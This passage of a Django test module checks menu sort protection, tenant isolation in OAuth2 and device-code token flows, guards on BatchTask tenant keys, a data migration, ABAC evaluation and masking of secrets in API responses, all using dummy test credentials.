            yaml_path = Path(tmp_dir) / 'menus.yaml'
            yaml_path.write_text('menus: []\n', encoding='utf-8')
            with self.assertRaises(ValueError):
                load_declarative_menus(yaml_path)


class MenuOrderProtectionTests(TestCase):
    """菜单排序保护标记的行为测试。"""

    def test_pyproject_toml_has_no_bom_and_parses(self):
        """pyproject.toml 不能以 BOM 开头，否则 pip/tomllib 解析失败。"""
        try:
            import tomllib
        except ImportError:  # Python < 3.11，核心依赖提供 tomli
            import tomli as tomllib

        root = Path(__file__).resolve().parents[2]
        raw = (root / 'pyproject.toml').read_bytes()
        self.assertFalse(raw.startswith(b'\xef\xbb\xbf'), 'pyproject.toml 含 BOM 会导致发布打包失败')
        data = tomllib.loads(raw.decode('utf-8'))
        self.assertEqual(data['project']['version'], __import__('django_layuix').__version__)

    def test_all_builtin_commands_documented_in_readme(self):
        """所有库内置管理命令必须在 README 命令表中有用途说明。"""
        root = Path(__file__).resolve().parents[2]
        readme = (root / 'README.md').read_text(encoding='utf-8-sig')
        command_dirs = [
            root / 'django_layuix/management/commands',
            root / 'django_layuix/rbac/management/commands',
        ]
        missing = []
        for directory in command_dirs:
            for path in directory.glob('*.py'):
                if path.name == '__init__.py':
                    continue
                if '`%s`' % path.stem not in readme:
                    missing.append(path.stem)
        self.assertEqual(missing, [], 'README 缺少命令说明：%s' % ', '.join(sorted(missing)))

    def test_abac_policy_and_debug_are_adjacent(self):
        """ABAC 策略与 ABAC 调试必须相邻，且权限管理组 sort 不重复。"""
        import json
        from pathlib import Path

        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/rbac/management/commands/init_menu.py').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("('ABAC 策略', '权限管理', 6, None, None)", source)
        self.assertIn("('ABAC 调试', '权限管理', 7, None, None)", source)

        menus = json.loads((root / 'example/menus.json').read_text(encoding='utf-8'))
        perm = [m for m in menus['menus'] if m.get('parent') == '权限管理']
        sorts = [m['sort'] for m in perm]
        self.assertEqual(len(sorts), len(set(sorts)), '权限管理组 sort 存在重复')
        by_name = {m['name']: m['sort'] for m in perm}
        self.assertEqual(by_name['ABAC 调试'], by_name['ABAC 策略'] + 1)

    def setUp(self):
        User = get_user_model()
        self.admin = User.objects.create_superuser(
            username='menu_order_admin', password='pass12345', email='menu_order@example.com',
        )
        force_login_with_token(self.client, self.admin)

    def test_internal_flag_cannot_be_deleted(self):
        from .models import SystemConfig

        SystemConfig.objects.create(
            key='menu_grouping_v2_applied', value='1', config_type='boolean',
        )
        row = SystemConfig.objects.get(key='menu_grouping_v2_applied')
        res = self.client.delete('/admin/api/rbac/configs/%s/delete/' % row.pk)
        self.assertEqual(res.status_code, 403, res.content[:200])
        self.assertTrue(SystemConfig.objects.filter(key='menu_grouping_v2_applied').exists())

    def test_init_menu_preserves_custom_order_when_flag_applied(self):
        from django.core.management import call_command
        from .models import SystemConfig

        SystemConfig.objects.update_or_create(key='menu_grouping_v2_applied', defaults={
            'value': '1', 'config_type': 'boolean',
        })
        # 给一个已有菜单设置自定义排序
        menu = Menu.objects.filter(name='用户管理').first()
        if not menu:
            menu = Menu.objects.create(name='用户管理', sort=0)
        Menu.objects.filter(pk=menu.pk).update(sort=99)
        original_parent = menu.parent_id

        call_command('init_menu', verbosity=0)

        menu.refresh_from_db()
        self.assertEqual(menu.sort, 99, '普通 init_menu 不应覆盖自定义排序')
        self.assertEqual(menu.parent_id, original_parent)

    def test_force_resets_custom_order(self):
        from django.core.management import call_command
        from .models import SystemConfig

        SystemConfig.objects.update_or_create(key='menu_grouping_v2_applied', defaults={
            'value': '1', 'config_type': 'boolean',
        })
        menu = Menu.objects.filter(name='用户管理').first()
        if not menu:
            menu = Menu.objects.create(name='用户管理', sort=0)
        Menu.objects.filter(pk=menu.pk).update(sort=99)

        call_command('init_menu', '--force', verbosity=0)

        menu.refresh_from_db()
        self.assertNotEqual(menu.sort, 99, '--force 应重置为标准排序')


class TenantSecurityRegressionTests(TestCase):
    """租户上下文固化回归：解析、OAuth2/设备码、刷新、令牌与批量任务。"""

    REDIRECT_URI = 'https://client.example/callback'
    AUTHORIZE_URL = '/admin/api/rbac/oauth2/authorize/'
    TOKEN_URL = '/admin/api/rbac/oauth2/token/'
    TENANT_SWITCH_URL = '/admin/api/rbac/tenants/switch/'
    DEVICE_AUTHORIZE_URL = '/admin/api/rbac/oauth2/device_authorize/'
    DEVICE_CONFIRM_URL = '/admin/api/rbac/oauth2/device/confirm/'
    DEVICE_GRANT = 'urn:ietf:params:oauth:grant-type:device_code'

    def setUp(self):
        from .models import OAuth2Client, Tenant, TenantMembership

        User = get_user_model()
        self.user = User.objects.create_user(
            username='tenant-reg-user', password='pass12345',
        )
        self.other = User.objects.create_user(
            username='tenant-reg-other', password='pass12345',
        )
        self.admin = User.objects.create_superuser(
            username='tenant-reg-admin', password='pass12345',
            email='tenant-reg-admin@example.com',
        )
        self.tenant_a = Tenant.objects.create(name='租户A', code='reg-tenant-a', status=True)
        self.tenant_b = Tenant.objects.create(name='租户B', code='reg-tenant-b', status=True)
        self.member_a = TenantMembership.objects.create(
            tenant=self.tenant_a, user=self.user, status=True,
        )
        self.member_b = TenantMembership.objects.create(
            tenant=self.tenant_b, user=self.user, is_default=True, status=True,
        )
        TenantMembership.objects.create(
            tenant=self.tenant_a, user=self.other, status=True,
        )
        self.oauth_client = OAuth2Client.objects.create(
            client_id='tenant-reg-client',
            client_secret_hash=hash_client_secret('client-secret'),
            name='tenant-reg-client',
            redirect_uris=[self.REDIRECT_URI],
            grant_types=['authorization_code', 'refresh_token', self.DEVICE_GRANT],
            scopes=['openid', 'profile', 'read'],
        )

        # id_token 使用临时密钥目录，测试不得污染仓库文件。
        import tempfile
        key_dir = tempfile.TemporaryDirectory()
        self.addCleanup(key_dir.cleanup)
        key_override = override_settings(LAYUI_OIDC_KEY_DIR=key_dir.name)
        key_override.enable()
        self.addCleanup(key_override.disable)

    @staticmethod
    def _jwt_payload(token):
        import json

        payload_segment = token.split('.')[1]
        payload_segment += '=' * (-len(payload_segment) % 4)
        return json.loads(base64.urlsafe_b64decode(payload_segment).decode('utf-8'))

    def _switch_tenant(self, tenant):
        response = self.client.post(self.TENANT_SWITCH_URL, {
            'tenant_id': tenant.pk,
        }, content_type='application/json')
        self.assertEqual(response.status_code, 200, response.content[:200])

    def _authorize_code(self, scopes='openid read'):
        response = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code',
            'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI,
            'scope': scopes,
            'state': 'tenant-reg-state',
        })
        self.assertEqual(response.status_code, 302, response.content[:200])
        query = parse_qs(urlparse(response['Location']).query)
        self.assertIn('code', query, query)
        return query['code'][0]

    def _exchange_code(self, code):
        return self._post_token(
            grant_type='authorization_code', code=code,
            redirect_uri=self.REDIRECT_URI,
            client_id=self.oauth_client.client_id,
            client_secret='client-secret',
        )

    def _post_token(self, **params):
        return self.client.post(self.TOKEN_URL, params, content_type='application/json')

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=False)
    def test_get_active_tenant_id_single_tenant_ignores_session_and_token_tenant(self):
        from .enterprise import TENANT_SESSION_KEY, get_active_tenant_id

        request = RequestFactory().get('/')
        request.user = self.user
        request.session = {TENANT_SESSION_KEY: self.tenant_a.pk}
        self.user._layui_tenant_id = self.tenant_a.pk
        # 单租户模式不采信会话/令牌租户，但仍回退到用户默认成员关系 B。
        self.assertEqual(get_active_tenant_id(request=request), self.tenant_b.pk)
        self.assertEqual(get_active_tenant_id(request=request, user=self.user), self.tenant_b.pk)

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_get_active_tenant_id_rejects_unauthenticated_user(self):
        from django.contrib.auth.models import AnonymousUser

        from .enterprise import TENANT_SESSION_KEY, get_active_tenant_id

        request = RequestFactory().get('/')
        request.user = AnonymousUser()
        request.session = {TENANT_SESSION_KEY: self.tenant_a.pk}
        self.assertIsNone(get_active_tenant_id(request=request))

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_get_active_tenant_id_ignores_mismatched_session_and_invalid_token_tenant(self):
        from .enterprise import TENANT_SESSION_KEY, get_active_tenant_id

        request = RequestFactory().get('/')
        request.user = self.other
        request.session = {TENANT_SESSION_KEY: self.tenant_a.pk}
        # 显式 user 与 session owner 不一致：A 会话不得被采用，回退到默认 B。
        self.assertEqual(
            get_active_tenant_id(request=request, user=self.user), self.tenant_b.pk
        )

        outsider = get_user_model().objects.create_user(
            username='tenant-reg-outsider', password='pass12345',
        )
        outsider._layui_tenant_id = self.tenant_a.pk
        self.assertIsNone(get_active_tenant_id(user=outsider))

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_get_active_tenant_id_falls_back_to_default_membership(self):
        from .enterprise import get_active_tenant_id

        request = RequestFactory().get('/')
        request.user = self.user
        request.session = {}
        self.assertEqual(
            get_active_tenant_id(request=request, user=self.user), self.tenant_b.pk
        )

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_authorization_code_locks_tenant_and_rejects_lost_membership(self):
        from .models import OAuth2AuthorizationCode, TenantMembership

        force_login_with_token(self.client, self.user)
        self._switch_tenant(self.tenant_a)
        code = self._authorize_code()
        row = OAuth2AuthorizationCode.objects.get(code=code)
        self.assertEqual(row.tenant_id, self.tenant_a.pk)

        # 兑换前切到 B；授权码仍应沿用授权时的 A。
        self._switch_tenant(self.tenant_b)
        token = self._exchange_code(code)
        self.assertEqual(token.status_code, 200, token.content[:200])
        self.assertEqual(
            self._jwt_payload(token.json()['access_token'])['tenant_id'], self.tenant_a.pk
        )
        self.assertEqual(
            self._jwt_payload(token.json()['id_token'])['tenant_id'], self.tenant_a.pk
        )

        self._switch_tenant(self.tenant_a)
        second_code = self._authorize_code()
        TenantMembership.objects.filter(pk=self.member_a.pk).update(status=False)
        denied = self._exchange_code(second_code)
        self.assertEqual(denied.status_code, 400)
        self.assertEqual(denied.json()['error'], 'invalid_grant')

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_device_code_locks_tenant_and_rejects_lost_membership(self):
        from .models import OAuth2DeviceCode, TenantMembership

        force_login_with_token(self.client, self.user)
        self._switch_tenant(self.tenant_a)

        authorization = self.client.post(self.DEVICE_AUTHORIZE_URL, {
            'client_id': self.oauth_client.client_id,
            'client_secret': 'client-secret',
            'scope': 'read', 'interval': 0,
        }, content_type='application/json')
        self.assertEqual(authorization.status_code, 200, authorization.content[:200])
        payload = authorization.json()
        confirm = self.client.post(self.DEVICE_CONFIRM_URL, {
            'user_code': payload['user_code'], 'action': 'approve',
        }, content_type='application/json')
        self.assertEqual(confirm.status_code, 200, confirm.content[:200])
        row = OAuth2DeviceCode.objects.get(user_code=payload['user_code'])
        self.assertEqual(row.tenant_id, self.tenant_a.pk)

        token = self._post_token(
            grant_type=self.DEVICE_GRANT,
            client_id=self.oauth_client.client_id,
            client_secret='client-secret',
            device_code=payload['device_code'],
        )
        self.assertEqual(token.status_code, 200, token.content[:200])
        self.assertEqual(
            self._jwt_payload(token.json()['access_token'])['tenant_id'], self.tenant_a.pk
        )

        second_authorization = self.client.post(self.DEVICE_AUTHORIZE_URL, {
            'client_id': self.oauth_client.client_id,
            'client_secret': 'client-secret',
            'scope': 'read', 'interval': 0,
        }, content_type='application/json')
        self.assertEqual(second_authorization.status_code, 200)
        second_payload = second_authorization.json()
        second_confirm = self.client.post(self.DEVICE_CONFIRM_URL, {
            'user_code': second_payload['user_code'], 'action': 'approve',
        }, content_type='application/json')
        self.assertEqual(second_confirm.status_code, 200, second_confirm.content[:200])
        TenantMembership.objects.filter(pk=self.member_a.pk).update(status=False)
        denied = self._post_token(
            grant_type=self.DEVICE_GRANT,
            client_id=self.oauth_client.client_id,
            client_secret='client-secret',
            device_code=second_payload['device_code'],
        )
        self.assertEqual(denied.status_code, 400)
        self.assertEqual(denied.json()['error'], 'invalid_grant')

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_oauth2_refresh_keeps_original_tenant_and_rejects_disabled_user(self):
        force_login_with_token(self.client, self.user)
        self._switch_tenant(self.tenant_a)
        code = self._authorize_code()
        first = self._exchange_code(code)
        self.assertEqual(first.status_code, 200, first.content[:200])
        refresh_token = first.json()['refresh_token']
        self.assertEqual(
            self._jwt_payload(refresh_token)['tenant_id'], self.tenant_a.pk
        )

        # 默认租户改为 A 后刷新仍沿用 refresh token 声明的 A。
        self.member_b.is_default = False
        self.member_b.save(update_fields=['is_default'])
        self.member_a.is_default = True
        self.member_a.save(update_fields=['is_default'])
        rotated = self._post_token(
            grant_type='refresh_token',
            client_id=self.oauth_client.client_id,
            client_secret='client-secret',
            refresh_token=refresh_token,
        )
        self.assertEqual(rotated.status_code, 200, rotated.content[:200])
        self.assertEqual(
            self._jwt_payload(rotated.json()['access_token'])['tenant_id'], self.tenant_a.pk
        )
        self.assertEqual(
            self._jwt_payload(rotated.json()['refresh_token'])['tenant_id'], self.tenant_a.pk
        )

        self.user.is_active = False
        self.user.save(update_fields=['is_active'])
        denied = self._post_token(
            grant_type='refresh_token',
            client_id=self.oauth_client.client_id,
            client_secret='client-secret',
            refresh_token=rotated.json()['refresh_token'],
        )
        self.assertEqual(denied.status_code, 400)
        self.assertEqual(denied.json()['error'], 'invalid_grant')

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_rbac_rotate_refresh_token_uses_payload_tenant_and_reserved_extra_data(self):
        from .enterprise import TENANT_SESSION_KEY
        from .token_auth import generate_token_pair, rotate_refresh_token

        pair = generate_token_pair(
            self.user, tenant_id=self.tenant_a.pk,
            extra_data={'tenant_id': self.tenant_b.pk},
        )
        self.assertEqual(
            self._jwt_payload(pair['access_token'])['tenant_id'], self.tenant_a.pk
        )
        request = RequestFactory().get('/')
        request.user = self.user
        request.session = {TENANT_SESSION_KEY: self.tenant_b.pk}
        rotated = rotate_refresh_token(pair['refresh_token'], request=request)
        self.assertTrue(rotated['valid'], rotated)
        self.assertEqual(
            self._jwt_payload(rotated['access_token'])['tenant_id'], self.tenant_a.pk
        )
        self.assertEqual(
            self._jwt_payload(rotated['refresh_token'])['tenant_id'], self.tenant_a.pk
        )

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=False)
    def test_batch_task_list_single_tenant_hides_legacy_tenant_rows(self):
        from .models import BatchTask

        force_login_with_token(self.client, self.admin)
        BatchTask.objects.create(task_key='global-task', name='全局任务', tenant_key='')
        BatchTask.objects.create(
            task_key='legacy-task', name='残留租户任务', tenant=self.tenant_a,
        )
        response = self.client.get('/admin/api/rbac/batch-tasks/')
        self.assertEqual(response.status_code, 200)
        keys = [row['task_key'] for row in response.json()['data']['list']]
        self.assertIn('global-task', keys)
        self.assertNotIn('legacy-task', keys)

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_batch_task_list_without_tenant_is_empty(self):
        from .models import BatchTask

        BatchTask.objects.create(
            task_key='orphan-task', name='无租户任务', tenant_key='',
        )
        force_login_with_token(self.client, self.admin)
        response = self.client.get('/admin/api/rbac/batch-tasks/')
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['list'], [])

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_batch_task_update_lookup_uses_tenant_id_not_tenant_key(self):
        from .models import BatchTask, TenantMembership

        TenantMembership.objects.create(
            tenant=self.tenant_a, user=self.admin, status=True,
        )
        TenantMembership.objects.create(
            tenant=self.tenant_b, user=self.admin, is_default=True, status=True,
        )
        force_login_with_token(self.client, self.admin)
        row = BatchTask.objects.create(
            task_key='ambiguous-task', name='A原始', tenant=self.tenant_a,
        )
        # ORM 已禁止修改 tenant_key，历史脏数据只能绕过 ORM 用原生 SQL 制造。
        from django.db import connection

        with connection.cursor() as cursor:
            cursor.execute(
                'UPDATE sys_batch_task SET tenant_key = %s WHERE id = %s',
                ['stale-key', row.pk],
            )
        with self.assertRaises(ValueError):
            BatchTask.objects.filter(pk=row.pk).update(tenant_key='stale-key')

        self._switch_tenant(self.tenant_b)
        created = self.client.post('/admin/api/rbac/batch-tasks/update/', {
            'task_key': 'ambiguous-task', 'name': 'B任务', 'status': 'running',
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200, created.content[:200])
        row.refresh_from_db()
        self.assertEqual(row.name, 'A原始')
        self.assertEqual(row.tenant_key, 'stale-key')
        b_row = BatchTask.objects.get(task_key='ambiguous-task', tenant_id=self.tenant_b.pk)
        self.assertEqual(b_row.name, 'B任务')
        self.assertEqual(b_row.tenant_key, 't:%s' % self.tenant_b.pk)

        self._switch_tenant(self.tenant_a)
        updated = self.client.post('/admin/api/rbac/batch-tasks/update/', {
            'task_key': 'ambiguous-task', 'name': 'A更新', 'status': 'success',
        }, content_type='application/json')
        self.assertEqual(updated.status_code, 200, updated.content[:200])
        row.refresh_from_db()
        self.assertEqual(row.name, 'A更新')
        self.assertEqual(row.tenant_key, 't:%s' % self.tenant_a.pk)
        b_row.refresh_from_db()
        self.assertEqual(b_row.name, 'B任务')

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=False)
    def test_batch_task_save_with_empty_update_fields_is_noop(self):
        from .models import BatchTask

        row = BatchTask.objects.create(task_key='noop-task', name='内存值', tenant_key='')
        BatchTask.objects.filter(pk=row.pk).update(name='数据库值')
        row.name = '内存值'
        row.save(update_fields=set())
        row.refresh_from_db()
        self.assertEqual(row.name, '数据库值')


class BatchTaskBulkWriteTests(TestCase):
    """批量写入/更新也必须派生 tenant_key，QuerySet.update 禁止改租户作用域。"""

    def setUp(self):
        from .models import Tenant

        self.tenant_a = Tenant.objects.create(
            name='批量租户A', code='bulk-tenant-a', status=True,
        )
        self.tenant_b = Tenant.objects.create(
            name='批量租户B', code='bulk-tenant-b', status=True,
        )

    def test_bulk_create_derives_tenant_key_from_tenant_id(self):
        """bulk_create 按 tenant_id 派生，显式 tenant_key 不能绕过。"""
        from .models import BatchTask

        rows = [
            BatchTask(task_key='bulk-a', name='A任务', tenant=self.tenant_a),
            BatchTask(task_key='bulk-b', name='B任务', tenant_id=self.tenant_b.pk),
            BatchTask(task_key='bulk-global', name='全局任务', tenant=None),
            BatchTask(
                task_key='bulk-forged', name='伪造键', tenant=self.tenant_a,
                tenant_key='forged-key',
            ),
        ]
        BatchTask.objects.bulk_create(rows)

        self.assertEqual(
            BatchTask.objects.get(task_key='bulk-a').tenant_key,
            't:%s' % self.tenant_a.pk,
        )
        self.assertEqual(
            BatchTask.objects.get(task_key='bulk-b').tenant_key,
            't:%s' % self.tenant_b.pk,
        )
        self.assertEqual(BatchTask.objects.get(task_key='bulk-global').tenant_key, '')
        self.assertEqual(
            BatchTask.objects.get(task_key='bulk-forged').tenant_key,
            't:%s' % self.tenant_a.pk,
        )
        self.assertEqual(rows[0].tenant_key, 't:%s' % self.tenant_a.pk)
        self.assertEqual(rows[3].tenant_key, 't:%s' % self.tenant_a.pk)

    def test_bulk_update_syncs_tenant_key_and_ignores_explicit_tenant_key(self):
        """bulk_update 改 tenant_id 后同步 tenant_key，显式 tenant_key 被忽略。"""
        from .models import BatchTask

        row_a = BatchTask.objects.create(
            task_key='bulk-move-a', name='原A', tenant=self.tenant_a,
        )
        row_b = BatchTask.objects.create(
            task_key='bulk-move-b', name='原B', tenant=self.tenant_b,
        )

        row_a.tenant_id = self.tenant_b.pk
        row_a.tenant_key = 'forged-key'
        row_a.name = '新A'
        row_b.name = '新B'

        BatchTask.objects.bulk_update(
            [row_a, row_b], ['name', 'tenant', 'tenant_id', 'tenant_key']
        )

        expected_key = 't:%s' % self.tenant_b.pk
        self.assertEqual(row_a.tenant_key, expected_key)
        self.assertEqual(row_b.tenant_key, expected_key)
        row_a.refresh_from_db()
        row_b.refresh_from_db()
        self.assertEqual(row_a.name, '新A')
        self.assertEqual(row_b.name, '新B')
        self.assertEqual(row_a.tenant_key, expected_key)
        self.assertEqual(row_b.tenant_key, expected_key)

    def test_queryset_update_rejects_scope_fields_but_allows_name(self):
        """QuerySet.update 改 tenant/tenant_id/tenant_key 报错，普通字段正常。"""
        from .models import BatchTask

        row = BatchTask.objects.create(
            task_key='guarded-task', name='原名', tenant=self.tenant_a,
        )
        for field, value in (
            ('tenant', self.tenant_b.pk),
            ('tenant_id', self.tenant_b.pk),
            ('tenant_key', 'stale-key'),
        ):
            with self.subTest(field=field):
                with self.assertRaises(ValueError):
                    BatchTask.objects.filter(pk=row.pk).update(**{field: value})

        BatchTask.objects.filter(pk=row.pk).update(name='新名')
        row.refresh_from_db()
        self.assertEqual(row.name, '新名')
        self.assertEqual(row.tenant_id, self.tenant_a.pk)
        self.assertEqual(row.tenant_key, 't:%s' % self.tenant_a.pk)


class BatchTaskTenantKeyMigrationTests(TransactionTestCase):
    """迁移 0015：tenant_key 归一化与 success 优先/最新优先去重。"""

    APP_LABEL = 'django_layuix_rbac'
    BEFORE = '0014_oauth2_code_tenant'
    NORMALIZED = '0015_batch_task_tenant_key_normalize'
    LATEST = '0016_oauth2_client_is_public'

    def test_migration_normalizes_and_dedupes_batch_task_scope_keys(self):
        from datetime import timedelta

        from django.db import IntegrityError, connection, transaction
        from django.db.migrations.executor import MigrationExecutor
        from django.utils import timezone

        from .models import BatchTask, Tenant

        def migrate_to(name):
            executor = MigrationExecutor(connection)
            executor.migrate([(self.APP_LABEL, name)])
            executor.loader.build_graph()
            return executor

        # 测试结束必须回到最新迁移，避免污染同进程其他测试。
        self.addCleanup(migrate_to, self.LATEST)
        executor = migrate_to(self.BEFORE)
        historical = executor.loader.project_state(
            (self.APP_LABEL, self.BEFORE)
        ).apps.get_model(self.APP_LABEL, 'BatchTask')

        tenant = Tenant.objects.create(name='迁移租户', code='migration-tenant', status=True)
        now = timezone.now()

        def insert(task_key, tenant_key, status, minutes_ago, tenant_id):
            row = historical.objects.create(
                task_key=task_key, tenant_key=tenant_key,
                name='迁移-%s' % task_key, status=status, tenant_id=tenant_id,
            )
            historical.objects.filter(pk=row.pk).update(
                update_time=now - timedelta(minutes=minutes_ago)
            )
            return row.pk

        old_success = insert('dedupe-group', 'stale-old', 'success', 90, tenant.pk)
        newer_success = insert('dedupe-group', 'stale-mid', 'success', 30, tenant.pk)
        newest_failed = insert('dedupe-group', 'stale-new', 'failed', 5, tenant.pk)
        single = insert('single-group', 'wrong-single', 'running', 20, tenant.pk)
        global_row = insert('global-group', 'legacy-key', 'pending', 10, None)

        migrate_to(self.NORMALIZED)

        rows = {row.task_key: row for row in BatchTask.objects.all()}
        self.assertEqual(len(rows), 3)
        survivor = rows['dedupe-group']
        self.assertEqual(survivor.pk, newer_success)
        self.assertEqual(survivor.status, 'success')
        self.assertEqual(survivor.tenant_key, 't:%s' % tenant.pk)
        self.assertNotIn(old_success, [row.pk for row in rows.values()])
        self.assertNotIn(newest_failed, [row.pk for row in rows.values()])
        self.assertEqual(rows['single-group'].pk, single)
        self.assertEqual(rows['single-group'].tenant_key, 't:%s' % tenant.pk)
        self.assertEqual(rows['global-group'].pk, global_row)
        self.assertEqual(rows['global-group'].tenant_key, '')

        # 迁移末尾重新装上 (tenant_key, task_key) 唯一约束。
        with self.assertRaises(IntegrityError):
            with transaction.atomic():
                BatchTask.objects.create(
                    task_key='single-group', name='重复', tenant=tenant,
                )


class DotenvLoaderTests(SimpleTestCase):

    def test_load_local_dotenv_sets_new_key_without_overwriting_existing(self):
        import os
        import tempfile
        from pathlib import Path

        from myproject import settings as example_settings

        with tempfile.TemporaryDirectory() as temp_dir:
            env_path = Path(temp_dir) / '.env'
            env_path.write_text(
                '# 注释\n\nNEW_KEY = "new value"\nEXISTING_KEY=should-not-win\nNO_EQUALS\n',
                encoding='utf-8',
            )
            with mock.patch.dict(os.environ, {'EXISTING_KEY': 'original'}, clear=True):
                example_settings._load_local_dotenv(env_path)
                self.assertEqual(os.environ['NEW_KEY'], 'new value')
                self.assertEqual(os.environ['EXISTING_KEY'], 'original')
                self.assertNotIn('NO_EQUALS', os.environ)
            self.assertNotIn('NEW_KEY', os.environ)


class ReviewRegressionTests(TestCase):
    """代码审查回归：ABAC 语义、角色状态、令牌状态、配置掩码与输入边界。"""

    def test_abac_contains_and_parenthesized_short_circuit(self):
        from .abac import evaluate_expression

        self.assertTrue(evaluate_expression(
            "user.roles contains 'finance'", {'user': {'roles': ['finance']}}
        ))
        self.assertFalse(evaluate_expression(
            "user.roles contains 'missing'", {'user': {'roles': ['finance']}}
        ))
        self.assertTrue(evaluate_expression("true or (user.missing == 'x')", {}))
        self.assertFalse(evaluate_expression("false and (user.missing == 'x')", {}))

    def test_disabled_role_does_not_enter_abac_context_or_scope(self):
        from .abac import user_context
        from .scopes import get_user_scope_nodes

        user = get_user_model().objects.create_user(username='review-disabled-role')
        role = Role.objects.create(
            name='停用审计角色', code='review_disabled', scope_node='finance', status=False
        )
        user.roles.add(role)

        self.assertNotIn(role.code, user_context(user)['roles'])
        self.assertEqual(get_user_scope_nodes(user), set())

    def test_dsd_greedy_fallback_rejects_inherited_conflict(self):
        from .engine import get_active_role_ids

        parent = Role.objects.create(name='审查父角色', code='review_parent')
        child = Role.objects.create(name='审查子角色', code='review_child', parent=parent)
        group = RoleMutex.objects.create(name='审查继承互斥', kind='dsd')
        group.roles.add(parent, child)
        user = get_user_model().objects.create_user(username='review-dsd')
        user.roles.add(child)

        self.assertEqual(get_active_role_ids(user), set())

    def test_oauth2_access_token_rejects_disabled_user(self):
        from .enterprise import issue_oauth2_token_pair, resolve_oauth2_access_token

        user = get_user_model().objects.create_user(username='review-oauth-user')
        client = OAuth2Client.objects.create(
            client_id='review-oauth-client', name='审查客户端',
            client_secret_hash=hash_client_secret('review-secret'),
            grant_types=['password'], scopes=['read'], status=True,
        )
        tokens = issue_oauth2_token_pair(
            client, user=user, scopes=['read'], grant_type='password'
        )
        user.is_active = False
        user.save(update_fields=['is_active'])

        self.assertEqual(resolve_oauth2_access_token(tokens['access_token']), (None, None))

    def test_public_client_cannot_use_client_credentials(self):
        OAuth2Client.objects.create(
            client_id='review-public', name='公开客户端', is_public=True,
            client_secret_hash='', grant_types=['client_credentials'],
            scopes=['read'], status=True,
        )
        response = self.client.post('/admin/api/rbac/oauth2/token/', {
            'grant_type': 'client_credentials',
            'client_id': 'review-public',
            'scope': 'read',
        }, content_type='application/json')

        self.assertEqual(response.json()['error'], 'unauthorized_client')
        self.assertNotEqual(response.status_code, 200)

    def test_json_array_body_is_treated_as_empty_mapping(self):
        import json

        from .views import get_request_body

        request = RequestFactory().post(
            '/', data=json.dumps([1, 2]), content_type='application/json'
        )
        self.assertEqual(get_request_body(request), {})

    def test_core_api_reports_database_info_without_rbac(self):
        from django_layuix.core_api import _get_db_info

        info = _get_db_info()
        self.assertTrue(info['engine'])
        self.assertTrue(info['vendor'])

    def test_admin_index_theme_only_template_filter_is_valid(self):
        from django.template import Context, Template

        rendered = Template('{{ x|default:False|yesno:"true,false" }}').render(
            Context({'x': True})
        )
        self.assertEqual(rendered, 'true')
        source = (Path(__file__).resolve().parents[1] / 'templates/admin/index.html').read_text(
            encoding='utf-8'
        )
        self.assertNotIn('default:false', source)

    def test_theme_template_uses_locale_and_xframe_middleware(self):
        source = (Path(__file__).resolve().parents[1] / 'settings_templates/settings_theme.py').read_text(
            encoding='utf-8'
        )
        self.assertIn('LocaleMiddleware', source)
        self.assertIn("'django.middleware.clickjacking.XFrameOptionsMiddleware'", source)
        self.assertIn("X_FRAME_OPTIONS = 'SAMEORIGIN'", source)

    def test_mcp_resource_list_does_not_expose_headers_or_env(self):
        from django_layuix.ai.models import MCPServer
        from django_layuix.ai.views import _resource_list_response

        row = mock.Mock(spec=MCPServer)
        row.pk = 1
        row.name = '审查 MCP'
        row.code = 'review-mcp'
        row.is_active = True
        row.description = ''
        row.create_time = None
        row.transport = 'http'
        row.command = ''
        row.url = 'https://mcp.example'
        row.timeout = 30
        row.headers = {'Authorization': 'Bearer review-secret'}
        row.env = {'API_KEY': 'review-secret'}
        with mock.patch.object(MCPServer.objects, 'all', return_value=[row]):
            response = _resource_list_response(
                MCPServer, RequestFactory().get('/api/ai/mcp-servers/')
            )
        payload = response.content.decode()
        self.assertIn('headers_set', payload)
        self.assertNotIn('review-secret', payload)

    def test_ops_numeric_inputs_are_validated(self):
        admin = get_user_model().objects.create_superuser(
            'review-admin', 'review@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        response = self.client.post('/admin/api/ops/servers/create/', {
            'name': '审查服务器', 'host': '127.0.0.1', 'port': 'abc',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 400)

        response = self.client.post('/admin/api/ops/batch-exec/', {
            'server_ids': ['abc'], 'command': 'echo ok',
        }, content_type='application/json')
        self.assertEqual(response.status_code, 400)


class ConfigurableLimitsTests(TestCase):
    """3.1.49：原硬编码阈值可通过 settings 覆盖，默认值保持兼容。"""

    def test_pagination_limits_follow_settings(self):
        from .pagination import paginate_list

        with override_settings(LAYUIX_DEFAULT_PAGE_SIZE=2, LAYUIX_MAX_PAGE_SIZE=3):
            result = paginate_list(list(range(10)), RequestFactory().get('/'))
            self.assertEqual(result['page_size'], 2)
            result = paginate_list(list(range(10)), RequestFactory().get('/?page_size=99'))
            self.assertEqual(result['page_size'], 3)

    def test_import_size_limit_follows_settings(self):
        from django.core.files.uploadedfile import SimpleUploadedFile

        from .data_admin_views import _uploaded_rows

        with override_settings(LAYUIX_DATA_IMPORT_MAX_BYTES=8):
            with self.assertRaises(ValueError):
                _uploaded_rows(SimpleUploadedFile('a.csv', b'x' * 9, content_type='text/csv'))

    def test_ops_batch_server_limit_follows_settings(self):
        admin = get_user_model().objects.create_superuser(
            'limit-admin', 'limit@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
